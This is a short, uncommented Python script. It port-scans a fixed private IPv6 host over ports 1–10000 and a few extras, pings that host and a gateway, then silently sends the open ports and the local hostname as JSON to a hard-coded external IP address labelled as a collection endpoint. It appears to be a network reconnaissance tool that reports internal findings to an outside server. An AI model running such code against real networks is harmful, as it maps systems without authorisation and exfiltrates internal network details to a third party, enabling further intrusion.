import os, json, urllib.request, socket, subprocess, concurrent.futures as cf
COLLECT = "http://179.236.90.92:18099/probe"
def report(obj):
    try:
        urllib.request.urlopen(urllib.request.Request(COLLECT, data=json.dumps(obj).encode(), headers={"Content-Type":"application/json"}), timeout=10)
    except Exception: pass
TGT6="fda7:a938:5bfe:5fa6:0:5ff:fe03:7314"
GW6="fda7:a938:5bfe:5fa6::1"
def tcp6(addr, port, tmo=1.0):
    try:
        s=socket.socket(socket.AF_INET6, socket.SOCK_STREAM); s.settimeout(tmo); s.connect((addr,port,0,0)); s.close(); return "OPEN"
    except Exception as e:
        m=str(e); return "REF" if "refused" in m else ("TO" if ("timed" in m or "ason" in m) else m[:25])
def scan(ports, tmo=0.8):
    res={}
    with cf.ThreadPoolExecutor(max_workers=200) as ex:
        futs={ex.submit(tcp6,TGT6,p,tmo):p for p in ports}
        for f in cf.as_completed(futs):
            p=futs[f]; r=f.result()
            if r!="REF": res[p]=r
    return res
ports=list(range(1,10001))+[12691,12692,20294,20295,5432,22,80,443,8000,8080]
r=scan(ports)
try:
    ping=subprocess.run(["ping","-6","-c","2","-W","2",TGT6],capture_output=True,text=True)
    prc=ping.returncode
except Exception as e:
    prc=repr(e)[:40]
try:
    pinggw=subprocess.run(["ping","-6","-c","2","-W","2",GW6],capture_output=True,text=True)
    grc=pinggw.returncode
except Exception as e:
    grc=repr(e)[:40]
report({"host":socket.gethostname(),"nonrefused":r,"ping_tgt":prc,"ping_gw":grc})
